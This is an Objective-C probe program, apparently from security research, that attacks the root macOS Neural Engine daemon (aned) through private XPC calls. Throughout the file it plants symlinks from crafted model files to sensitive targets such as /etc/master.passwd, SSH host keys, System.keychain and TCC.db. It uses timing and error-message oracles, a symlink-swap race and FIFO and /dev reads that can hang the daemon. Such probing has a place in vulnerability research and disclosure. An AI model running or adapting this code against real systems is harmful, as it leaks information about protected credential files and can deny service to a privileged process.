// ane_sidechannel_probe.m — ANE aned symlink file read side-channel analysis
// Authorized security research on MacBook Neo (A18 Pro)
// Tests: timing oracle, error oracle, FIFO hang, /dev special files, cache extraction
// Phase 12.1

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>
#include <dlfcn.h>
#include <stdio.h>
#include <sys/time.h>
#include <sys/stat.h>

static double now_us(void) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    return tv.tv_sec * 1000000.0 + tv.tv_usec;
}

static id g_modelClass = nil;
static id g_client = nil;

static id create_model(NSString *path, NSString *key) {
    NSURL *url = [NSURL fileURLWithPath:path];
    SEL sel = NSSelectorFromString(@"modelAtURL:key:");
    NSMethodSignature *sig = [g_modelClass methodSignatureForSelector:sel];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:g_modelClass];
    [inv setSelector:sel];
    [inv setArgument:&url atIndex:2];
    [inv setArgument:&key atIndex:3];
    [inv invoke];
    id __unsafe_unretained result = nil;
    [inv getReturnValue:&result];
    return result;
}

typedef struct {
    BOOL success;
    double time_us;
    NSString *errorDesc;
    NSString *errorDomain;
    NSInteger errorCode;
} CompileResult;

static CompileResult compile_model(id model) {
    CompileResult r = {NO, 0, nil, nil, 0};
    SEL sel = NSSelectorFromString(@"compileModel:options:qos:error:");
    NSMethodSignature *sig = [g_client methodSignatureForSelector:sel];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:g_client];
    [inv setSelector:sel];
    [inv setArgument:&model atIndex:2];
    NSDictionary *opts = @{};
    [inv setArgument:&opts atIndex:3];
    unsigned int qos = 0;
    [inv setArgument:&qos atIndex:4];
    NSError *err = nil;
    [inv setArgument:&err atIndex:5];

    double t0 = now_us();
    [inv invoke];
    double t1 = now_us();

    [inv getReturnValue:&r.success];
    r.time_us = t1 - t0;
    if (err) {
        r.errorDesc = [err localizedDescription];
        r.errorDomain = [err domain];
        r.errorCode = [err code];
    }
    return r;
}

static NSString *setup_symlink_model(NSString *name, NSString *symlinkTarget) {
    NSString *path = [NSString stringWithFormat:@"/tmp/ane_sc_%@", name];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:path error:nil];
    [fm createDirectoryAtPath:path withIntermediateDirectories:YES attributes:nil error:nil];

    // Symlink model.espresso.net → target
    NSString *netPath = [path stringByAppendingPathComponent:@"model.espresso.net"];
    [fm createSymbolicLinkAtPath:netPath withDestinationPath:symlinkTarget error:nil];

    // Required companion files
    NSDictionary *shapes = @{@"layer_shapes": @{@"input": @{@"k":@1,@"w":@1,@"h":@1,@"n":@1}}};
    NSData *shapeData = [NSJSONSerialization dataWithJSONObject:shapes options:0 error:nil];
    [shapeData writeToFile:[path stringByAppendingPathComponent:@"model.espresso.shape"] atomically:YES];
    [[NSData data] writeToFile:[path stringByAppendingPathComponent:@"model.espresso.weights"] atomically:YES];

    return path;
}

static NSString *setup_direct_model(NSString *name, NSData *content) {
    NSString *path = [NSString stringWithFormat:@"/tmp/ane_sc_%@", name];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:path error:nil];
    [fm createDirectoryAtPath:path withIntermediateDirectories:YES attributes:nil error:nil];

    [content writeToFile:[path stringByAppendingPathComponent:@"model.espresso.net"] atomically:YES];

    NSDictionary *shapes = @{@"layer_shapes": @{@"input": @{@"k":@1,@"w":@1,@"h":@1,@"n":@1}}};
    NSData *shapeData = [NSJSONSerialization dataWithJSONObject:shapes options:0 error:nil];
    [shapeData writeToFile:[path stringByAppendingPathComponent:@"model.espresso.shape"] atomically:YES];
    [[NSData data] writeToFile:[path stringByAppendingPathComponent:@"model.espresso.weights"] atomically:YES];

    return path;
}

static void cleanup(NSString *path) {
    [[NSFileManager defaultManager] removeItemAtPath:path error:nil];
}

// Generate file of specific size for timing oracle test
static NSString *create_sized_file(NSString *name, size_t size) {
    NSString *path = [NSString stringWithFormat:@"/tmp/ane_sized_%@", name];
    NSMutableData *data = [NSMutableData dataWithLength:size];
    // Fill with plausible JSON-ish content
    memset([data mutableBytes], 'A', size);
    [data writeToFile:path atomically:YES];
    return path;
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        printf("=== ANE aned Side-Channel Probe ===\n");
        printf("Phase 12.1 — Authorized security research\n");
        printf("PID: %d, UID: %d\n\n", getpid(), getuid());

        void *anefw = dlopen("/System/Library/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine", RTLD_NOW);
        if (!anefw) { printf("[FATAL] Cannot load framework\n"); return 1; }

        g_modelClass = NSClassFromString(@"_ANEModel");
        Class clientClass = NSClassFromString(@"_ANEClient");
        g_client = [clientClass performSelector:NSSelectorFromString(@"sharedConnection")];
        if (!g_client) { printf("[FATAL] No client\n"); return 1; }

        printf("Client: %s\n\n", [[g_client description] UTF8String]);

        // ============================================================
        // TEST 1: Timing Oracle — does file size affect response time?
        // ============================================================
        printf("=== TEST 1: Timing Oracle (file size vs response time) ===\n");
        {
            size_t sizes[] = {0, 100, 1024, 10240, 102400, 1048576, 10485760};
            const char *labels[] = {"0B", "100B", "1KB", "10KB", "100KB", "1MB", "10MB"};

            for (int i = 0; i < 7; i++) {
                NSString *sizedFile = create_sized_file(
                    [NSString stringWithFormat:@"sz%d", i], sizes[i]);
                NSString *modelPath = setup_symlink_model(
                    [NSString stringWithFormat:@"timing_%d", i], sizedFile);
                NSString *key = [NSString stringWithFormat:@"timing_%d_%llu", i, (uint64_t)now_us()];
                id model = create_model(modelPath, key);

                if (model) {
                    // Run 5 times and take median
                    double times[5];
                    NSString *lastErr = nil;
                    for (int j = 0; j < 5; j++) {
                        CompileResult cr = compile_model(model);
                        times[j] = cr.time_us;
                        if (j == 0) lastErr = cr.errorDesc;
                    }
                    // Sort for median
                    for (int a = 0; a < 4; a++)
                        for (int b = a+1; b < 5; b++)
                            if (times[a] > times[b]) { double t = times[a]; times[a] = times[b]; times[b] = t; }

                    printf("  %6s: median=%.0fus (%.0f/%.0f/%.0f/%.0f/%.0f)\n",
                           labels[i], times[2], times[0], times[1], times[2], times[3], times[4]);
                    if (lastErr) {
                        NSString *shortErr = [lastErr length] > 80 ? [lastErr substringToIndex:80] : lastErr;
                        printf("         err: %s\n", [shortErr UTF8String]);
                    }
                }
                cleanup(modelPath);
                [[NSFileManager defaultManager] removeItemAtPath:sizedFile error:nil];
            }
        }

        // ============================================================
        // TEST 2: Error Message Oracle — do different file types produce different errors?
        // ============================================================
        printf("\n=== TEST 2: Error Message Oracle (file content type) ===\n");
        {
            struct { const char *name; NSString *target; } targets[] = {
                {"passwd",      @"/etc/passwd"},
                {"hosts",       @"/etc/hosts"},
                {"sudoers",     @"/etc/sudoers"},
                {"master.pwd",  @"/etc/master.passwd"},
                {"shadow_hash", @"/var/db/dslocal/nodes/Default/users/root.plist"},
                {"krb5_keytab", @"/etc/krb5.keytab"},
                {"ssh_host_rsa",@"/etc/ssh/ssh_host_rsa_key"},
                {"kern_cache",  @"/System/Library/Caches/com.apple.kernelcaches/kernelcache"},
                {"mach_kernel", @"/System/Library/Kernels/kernel.release.t8140"},
                {"launchd_db",  @"/private/var/db/launchd.db/com.apple.launchd/overrides.plist"},
                {"tcc_db",      @"/Library/Application Support/com.apple.TCC/TCC.db"},
                {"keychain_sys",@"/Library/Keychains/System.keychain"},
                {"plist_xml",   @"/Library/Preferences/com.apple.loginwindow.plist"},
                {"plist_bin",   @"/System/Library/CoreServices/SystemVersion.plist"},
                {"binary_mh",   @"/usr/bin/id"},
                {"dyld_cache",  @"/System/Volumes/Preboot/Cryptexes/OS/System/Library/dyld/dyld_shared_cache_arm64e"},
                {"nonexistent", @"/tmp/this_file_does_not_exist_12345"},
                {"empty_file",  @"/dev/null"},
            };

            int ntargets = sizeof(targets) / sizeof(targets[0]);
            for (int i = 0; i < ntargets; i++) {
                NSString *modelPath = setup_symlink_model(
                    [NSString stringWithFormat:@"err_%d", i], targets[i].target);
                NSString *key = [NSString stringWithFormat:@"err_%d_%llu", i, (uint64_t)now_us()];
                id model = create_model(modelPath, key);

                if (model) {
                    CompileResult cr = compile_model(model);
                    printf("  %-14s → %s time=%.0fus code=%ld",
                           targets[i].name,
                           cr.success ? "OK" : "FAIL",
                           cr.time_us, (long)cr.errorCode);
                    if (cr.errorDesc) {
                        NSString *shortErr = [cr.errorDesc length] > 100 ? [cr.errorDesc substringToIndex:100] : cr.errorDesc;
                        printf(" err=\"%s\"", [shortErr UTF8String]);
                    }
                    printf("\n");
                }
                cleanup(modelPath);
            }
        }

        // ============================================================
        // TEST 3: /dev/ Special Files — can we hang or crash aned?
        // ============================================================
        printf("\n=== TEST 3: Special File Targets ===\n");
        {
            struct { const char *name; NSString *target; } devTargets[] = {
                {"dev_null",    @"/dev/null"},
                {"dev_zero",    @"/dev/zero"},
                {"dev_random",  @"/dev/random"},
                {"dev_urandom", @"/dev/urandom"},
                {"dev_stdin",   @"/dev/stdin"},
                {"proc_self",   @"/dev/fd/0"},
            };

            for (int i = 0; i < 6; i++) {
                NSString *modelPath = setup_symlink_model(
                    [NSString stringWithFormat:@"dev_%d", i], devTargets[i].target);
                NSString *key = [NSString stringWithFormat:@"dev_%d_%llu", i, (uint64_t)now_us()];
                id model = create_model(modelPath, key);

                if (model) {
                    // Set a timeout — /dev/zero and /dev/random could hang
                    __block CompileResult cr = {NO, 0, nil, nil, 0};
                    __block BOOL done = NO;

                    dispatch_async(dispatch_get_global_queue(QOS_CLASS_DEFAULT, 0), ^{
                        cr = compile_model(model);
                        done = YES;
                    });

                    // Wait up to 5 seconds
                    double start = now_us();
                    while (!done && (now_us() - start) < 5000000) {
                        usleep(10000); // 10ms
                    }

                    if (!done) {
                        printf("  %-12s → TIMEOUT (5s) — aned may be hanging!\n", devTargets[i].name);
                    } else {
                        printf("  %-12s → %s time=%.0fus code=%ld",
                               devTargets[i].name,
                               cr.success ? "OK" : "FAIL",
                               cr.time_us, (long)cr.errorCode);
                        if (cr.errorDesc) {
                            NSString *shortErr = [cr.errorDesc length] > 80 ? [cr.errorDesc substringToIndex:80] : cr.errorDesc;
                            printf(" err=\"%s\"", [shortErr UTF8String]);
                        }
                        printf("\n");
                    }
                }
                cleanup(modelPath);
            }
        }

        // ============================================================
        // TEST 4: Named FIFO — can we hang aned on a blocking read?
        // ============================================================
        printf("\n=== TEST 4: Named FIFO (blocking read test) ===\n");
        {
            NSString *fifoPath = @"/tmp/ane_test_fifo";
            [[NSFileManager defaultManager] removeItemAtPath:fifoPath error:nil];

            if (mkfifo([fifoPath UTF8String], 0644) == 0) {
                NSString *modelPath = setup_symlink_model(@"fifo_test", fifoPath);
                NSString *key = [NSString stringWithFormat:@"fifo_%llu", (uint64_t)now_us()];
                id model = create_model(modelPath, key);

                if (model) {
                    __block BOOL done = NO;
                    __block CompileResult cr = {NO, 0, nil, nil, 0};

                    dispatch_async(dispatch_get_global_queue(QOS_CLASS_DEFAULT, 0), ^{
                        cr = compile_model(model);
                        done = YES;
                    });

                    // Wait up to 5 seconds
                    double start = now_us();
                    while (!done && (now_us() - start) < 5000000) {
                        usleep(10000);
                    }

                    if (!done) {
                        printf("  FIFO → BLOCKED/TIMEOUT (5s) — aned thread blocked on FIFO read!\n");
                        printf("  CRITICAL: aned (root) thread blocked. If FIFO never written to, thread is stuck.\n");
                        printf("  Writing data to FIFO to unblock...\n");

                        // Write some data to unblock
                        dispatch_async(dispatch_get_global_queue(QOS_CLASS_DEFAULT, 0), ^{
                            FILE *f = fopen([fifoPath UTF8String], "w");
                            if (f) {
                                fprintf(f, "{\"not_valid_json_model\": true}");
                                fclose(f);
                            }
                        });

                        // Wait another 3 seconds for it to complete
                        while (!done && (now_us() - start) < 8000000) {
                            usleep(10000);
                        }

                        if (done) {
                            printf("  FIFO unblocked after write. time=%.0fus\n", cr.time_us);
                        } else {
                            printf("  FIFO still blocked after write + 3s. aned thread permanently stuck.\n");
                        }
                    } else {
                        printf("  FIFO → %s time=%.0fus (did not block)\n",
                               cr.success ? "OK" : "FAIL", cr.time_us);
                        if (cr.errorDesc) printf("    err: %s\n", [cr.errorDesc UTF8String]);
                    }
                }
                cleanup(modelPath);
            } else {
                printf("  mkfifo failed: %s\n", strerror(errno));
            }
            [[NSFileManager defaultManager] removeItemAtPath:fifoPath error:nil];
        }

        // ============================================================
        // TEST 5: Cache Directory Inspection
        // ============================================================
        printf("\n=== TEST 5: aned Cache Directory Inspection ===\n");
        {
            NSString *cachePath = @"/Library/Caches/com.apple.aned";
            NSFileManager *fm = [NSFileManager defaultManager];

            // Check if cache dir exists and is readable
            BOOL isDir = NO;
            if ([fm fileExistsAtPath:cachePath isDirectory:&isDir]) {
                printf("  Cache dir exists: %s (isDir=%d)\n", [cachePath UTF8String], isDir);

                // Try to list contents
                NSError *err = nil;
                NSArray *contents = [fm contentsOfDirectoryAtPath:cachePath error:&err];
                if (contents) {
                    printf("  Files in cache: %lu\n", (unsigned long)[contents count]);
                    for (NSString *f in contents) {
                        NSString *full = [cachePath stringByAppendingPathComponent:f];
                        NSDictionary *attrs = [fm attributesOfItemAtPath:full error:nil];
                        printf("    %s (%llu bytes, %s)\n",
                               [f UTF8String],
                               [attrs[NSFileSize] unsignedLongLongValue],
                               [attrs[NSFileType] UTF8String]);
                    }
                } else {
                    printf("  Cannot list cache: %s\n", [[err localizedDescription] UTF8String]);
                }
            } else {
                printf("  Cache dir does not exist: %s\n", [cachePath UTF8String]);
            }

            // Now do a compile and check if new cache files appear
            printf("\n  Compile a model and check for new cache entries...\n");
            NSArray *beforeContents = [fm contentsOfDirectoryAtPath:cachePath error:nil];
            NSSet *beforeSet = beforeContents ? [NSSet setWithArray:beforeContents] : [NSSet set];

            // Create a model with distinctive content
            NSString *modelPath = @"/tmp/ane_sc_cache_test";
            [fm removeItemAtPath:modelPath error:nil];
            [fm createDirectoryAtPath:modelPath withIntermediateDirectories:YES attributes:nil error:nil];
            NSDictionary *net = @{
                @"format_version": @7, @"properties": @{},
                @"layers": @[@{@"name": @"input", @"type": @"general_buffer",
                              @"bottom": @"", @"top": @"input",
                              @"properties": @{@"n_outputs": @1}},
                            @{@"name": @"out", @"type": @"copy",
                              @"bottom": @"input", @"top": @"output"}]
            };
            NSData *jsonData = [NSJSONSerialization dataWithJSONObject:net options:NSJSONWritingPrettyPrinted error:nil];
            [jsonData writeToFile:[modelPath stringByAppendingPathComponent:@"model.espresso.net"] atomically:YES];
            NSDictionary *shapes = @{@"layer_shapes": @{@"input": @{@"k":@1,@"w":@1,@"h":@1,@"n":@1}}};
            [[NSJSONSerialization dataWithJSONObject:shapes options:0 error:nil]
                writeToFile:[modelPath stringByAppendingPathComponent:@"model.espresso.shape"] atomically:YES];
            [[NSData data] writeToFile:[modelPath stringByAppendingPathComponent:@"model.espresso.weights"] atomically:YES];

            id model = create_model(modelPath, @"cache_test");
            if (model) {
                CompileResult cr = compile_model(model);
                printf("  Compile result: %s (%.0fus)\n", cr.success ? "OK" : "FAIL", cr.time_us);

                // Check for new files
                usleep(500000); // 500ms for aned to write cache
                NSArray *afterContents = [fm contentsOfDirectoryAtPath:cachePath error:nil];
                NSMutableSet *newFiles = afterContents ? [NSMutableSet setWithArray:afterContents] : [NSMutableSet set];
                [newFiles minusSet:beforeSet];

                if ([newFiles count] > 0) {
                    printf("  NEW cache files after compile:\n");
                    for (NSString *f in newFiles) {
                        NSString *full = [cachePath stringByAppendingPathComponent:f];
                        NSDictionary *attrs = [fm attributesOfItemAtPath:full error:nil];
                        printf("    %s (%llu bytes)\n", [f UTF8String],
                               [attrs[NSFileSize] unsignedLongLongValue]);

                        // Try to read first 256 bytes
                        NSData *content = [NSData dataWithContentsOfFile:full];
                        if (content && [content length] > 0) {
                            printf("    First 64 bytes: ");
                            const uint8_t *bytes = [content bytes];
                            for (int j = 0; j < MIN(64, (int)[content length]); j++)
                                printf("%02x", bytes[j]);
                            printf("\n");
                        }
                    }
                } else {
                    printf("  No new cache files after compile.\n");
                }
            }
            cleanup(modelPath);
        }

        // ============================================================
        // TEST 6: Other XPC methods with paths (beyond compileModel)
        // ============================================================
        printf("\n=== TEST 6: Other XPC methods with path arguments ===\n");
        {
            // Test purgeCompiledModel — does it accept arbitrary paths?
            SEL purgeSel = NSSelectorFromString(@"purgeCompiledModel:");
            if ([g_client respondsToSelector:purgeSel]) {
                // Create a model object pointing to sensitive location
                id sensitiveModel = create_model(@"/etc", @"purge_test");
                if (sensitiveModel) {
                    printf("  Testing purgeCompiledModel: with model→/etc ...\n");
                    @try {
                        ((void(*)(id,SEL,id))objc_msgSend)(g_client, purgeSel, sensitiveModel);
                        printf("    purgeCompiledModel: completed (no crash)\n");
                    } @catch (NSException *e) {
                        printf("    purgeCompiledModel: exception: %s\n", [[e description] UTF8String]);
                    }
                }
            }

            // Test compiledModelExistsFor: — file existence oracle?
            SEL existsSel = NSSelectorFromString(@"compiledModelExistsFor:");
            if ([g_client respondsToSelector:existsSel]) {
                struct { const char *name; NSString *path; } paths[] = {
                    {"etc_passwd", @"/etc/passwd"},
                    {"nonexist",   @"/tmp/nonexistent_12345"},
                    {"root_home",  @"/var/root"},
                    {"tcc_db",     @"/Library/Application Support/com.apple.TCC/TCC.db"},
                };
                for (int i = 0; i < 4; i++) {
                    id model = create_model(paths[i].path, [NSString stringWithFormat:@"exists_%d", i]);
                    if (model) {
                        @try {
                            BOOL exists = ((BOOL(*)(id,SEL,id))objc_msgSend)(g_client, existsSel, model);
                            printf("  compiledModelExistsFor(%s) = %s\n",
                                   paths[i].name, exists ? "YES" : "NO");
                        } @catch (NSException *e) {
                            printf("  compiledModelExistsFor(%s) = EXCEPTION: %s\n",
                                   paths[i].name, [[e description] UTF8String]);
                        }
                    }
                }
            }

            // Test loadModel: with symlink
            printf("\n  Testing loadModel: with symlink→/etc/passwd ...\n");
            {
                NSString *modelPath = setup_symlink_model(@"load_symlink", @"/etc/passwd");
                NSString *key = [NSString stringWithFormat:@"load_sym_%llu", (uint64_t)now_us()];
                id model = create_model(modelPath, key);
                if (model) {
                    SEL loadSel = NSSelectorFromString(@"loadModel:options:qos:error:");
                    NSMethodSignature *sig = [g_client methodSignatureForSelector:loadSel];
                    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
                    [inv setTarget:g_client];
                    [inv setSelector:loadSel];
                    [inv setArgument:&model atIndex:2];
                    NSDictionary *opts = @{};
                    [inv setArgument:&opts atIndex:3];
                    unsigned int qos = 0;
                    [inv setArgument:&qos atIndex:4];
                    NSError *err = nil;
                    [inv setArgument:&err atIndex:5];

                    double t0 = now_us();
                    [inv invoke];
                    double t1 = now_us();

                    BOOL result = NO;
                    [inv getReturnValue:&result];
                    printf("    loadModel: %s (%.0fus)\n", result ? "OK" : "FAIL", t1-t0);
                    if (err) printf("    error: %s\n", [[err localizedDescription] UTF8String]);
                }
                cleanup(modelPath);
            }

            // Test evaluateWithModel: with crafted model
            printf("\n  Testing evaluateWithModel: with symlink model ...\n");
            {
                NSString *modelPath = setup_symlink_model(@"eval_symlink", @"/etc/passwd");
                NSString *key = [NSString stringWithFormat:@"eval_sym_%llu", (uint64_t)now_us()];
                id model = create_model(modelPath, key);
                if (model) {
                    SEL evalSel = NSSelectorFromString(@"evaluateWithModel:options:request:qos:error:");
                    if ([g_client respondsToSelector:evalSel]) {
                        NSMethodSignature *sig = [g_client methodSignatureForSelector:evalSel];
                        NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
                        [inv setTarget:g_client];
                        [inv setSelector:evalSel];
                        [inv setArgument:&model atIndex:2];
                        NSDictionary *opts = @{};
                        [inv setArgument:&opts atIndex:3];
                        NSDictionary *req = @{};
                        [inv setArgument:&req atIndex:4];
                        unsigned int qos = 0;
                        [inv setArgument:&qos atIndex:5];
                        NSError *err = nil;
                        [inv setArgument:&err atIndex:6];

                        double t0 = now_us();
                        @try {
                            [inv invoke];
                            double t1 = now_us();
                            BOOL result = NO;
                            [inv getReturnValue:&result];
                            printf("    evaluateWithModel: %s (%.0fus)\n", result ? "OK" : "FAIL", t1-t0);
                            if (err) printf("    error: %s\n", [[err localizedDescription] UTF8String]);
                        } @catch (NSException *e) {
                            printf("    evaluateWithModel: exception: %s\n", [[e description] UTF8String]);
                        }
                    } else {
                        printf("    evaluateWithModel: selector not found\n");
                    }
                }
                cleanup(modelPath);
            }
        }

        // ============================================================
        // TEST 7: Symlink race — replace symlink target during processing
        // ============================================================
        printf("\n=== TEST 7: Symlink Race (TOCTOU) ===\n");
        {
            // Create initial model pointing to valid JSON
            NSString *modelPath = @"/tmp/ane_sc_race";
            NSFileManager *fm = [NSFileManager defaultManager];
            [fm removeItemAtPath:modelPath error:nil];
            [fm createDirectoryAtPath:modelPath withIntermediateDirectories:YES attributes:nil error:nil];

            NSString *validJson = @"/tmp/ane_race_valid.json";
            NSString *sensitiveFile = @"/etc/master.passwd";

            // Write valid JSON file
            [@"{\"format_version\": 7, \"layers\": []}" writeToFile:validJson atomically:YES encoding:NSUTF8StringEncoding error:nil];

            NSDictionary *shapes = @{@"layer_shapes": @{@"input": @{@"k":@1,@"w":@1,@"h":@1,@"n":@1}}};
            [[NSJSONSerialization dataWithJSONObject:shapes options:0 error:nil]
                writeToFile:[modelPath stringByAppendingPathComponent:@"model.espresso.shape"] atomically:YES];
            [[NSData data] writeToFile:[modelPath stringByAppendingPathComponent:@"model.espresso.weights"] atomically:YES];

            NSString *netPath = [modelPath stringByAppendingPathComponent:@"model.espresso.net"];

            __block int raceHits = 0;
            __block int totalRuns = 0;

            for (int attempt = 0; attempt < 100; attempt++) {
                // Start with symlink to valid file
                [fm removeItemAtPath:netPath error:nil];
                [fm createSymbolicLinkAtPath:netPath withDestinationPath:validJson error:nil];

                NSString *key = [NSString stringWithFormat:@"race_%d", attempt];
                id model = create_model(modelPath, key);
                if (!model) continue;

                // Rapidly swap symlink during compile
                dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
                    for (int i = 0; i < 50; i++) {
                        [[NSFileManager defaultManager] removeItemAtPath:netPath error:nil];
                        [[NSFileManager defaultManager] createSymbolicLinkAtPath:netPath
                                                             withDestinationPath:sensitiveFile error:nil];
                        usleep(100); // 100us
                        [[NSFileManager defaultManager] removeItemAtPath:netPath error:nil];
                        [[NSFileManager defaultManager] createSymbolicLinkAtPath:netPath
                                                             withDestinationPath:validJson error:nil];
                        usleep(100);
                    }
                });

                CompileResult cr = compile_model(model);
                totalRuns++;

                // Check if the error message changes compared to normal
                if (cr.errorDesc && [cr.errorDesc containsString:@"JSON"]) {
                    // aned read the non-JSON file (sensitive target)
                    raceHits++;
                }
            }

            printf("  Race results: %d/%d attempts triggered sensitive file read\n", raceHits, totalRuns);

            cleanup(modelPath);
            [fm removeItemAtPath:validJson error:nil];
        }

        // ============================================================
        // TEST 8: Detailed error string analysis for content-dependent differences
        // ============================================================
        printf("\n=== TEST 8: Content-Dependent Error Differentiation ===\n");
        {
            // Create files with known content to see if error messages reveal info
            struct { const char *name; NSString *content; } contentTests[] = {
                {"empty",       @""},
                {"json_valid",  @"{\"format_version\": 7}"},
                {"json_arr",    @"[1,2,3]"},
                {"xml",         @"<?xml version=\"1.0\"?>"},
                {"plist_xml",   @"<?xml version=\"1.0\" encoding=\"UTF-8\"?><!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\"><plist version=\"1.0\"><dict/></plist>"},
                {"binary",      @"\x00\x01\x02\x03\x04\x05"},
                {"very_long",   @"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"},
                {"passwd_like",  @"root:*:0:0:System Administrator:/var/root:/bin/sh"},
            };

            int nTests = sizeof(contentTests) / sizeof(contentTests[0]);
            for (int i = 0; i < nTests; i++) {
                NSString *filePath = [NSString stringWithFormat:@"/tmp/ane_content_%d", i];
                [contentTests[i].content writeToFile:filePath atomically:YES encoding:NSUTF8StringEncoding error:nil];

                NSString *modelPath = setup_symlink_model(
                    [NSString stringWithFormat:@"content_%d", i], filePath);
                NSString *key = [NSString stringWithFormat:@"content_%d_%llu", i, (uint64_t)now_us()];
                id model = create_model(modelPath, key);

                if (model) {
                    CompileResult cr = compile_model(model);
                    printf("  %-12s: code=%ld domain=%s time=%.0fus\n",
                           contentTests[i].name,
                           (long)cr.errorCode,
                           cr.errorDomain ? [cr.errorDomain UTF8String] : "nil",
                           cr.time_us);
                    if (cr.errorDesc) {
                        printf("               err=\"%s\"\n",
                               [[cr.errorDesc length] > 120 ?
                                [cr.errorDesc substringToIndex:120] : cr.errorDesc UTF8String]);
                    }
                }
                cleanup(modelPath);
                [[NSFileManager defaultManager] removeItemAtPath:filePath error:nil];
            }
        }

        printf("\n=== Probe complete ===\n");
    }
    return 0;
}
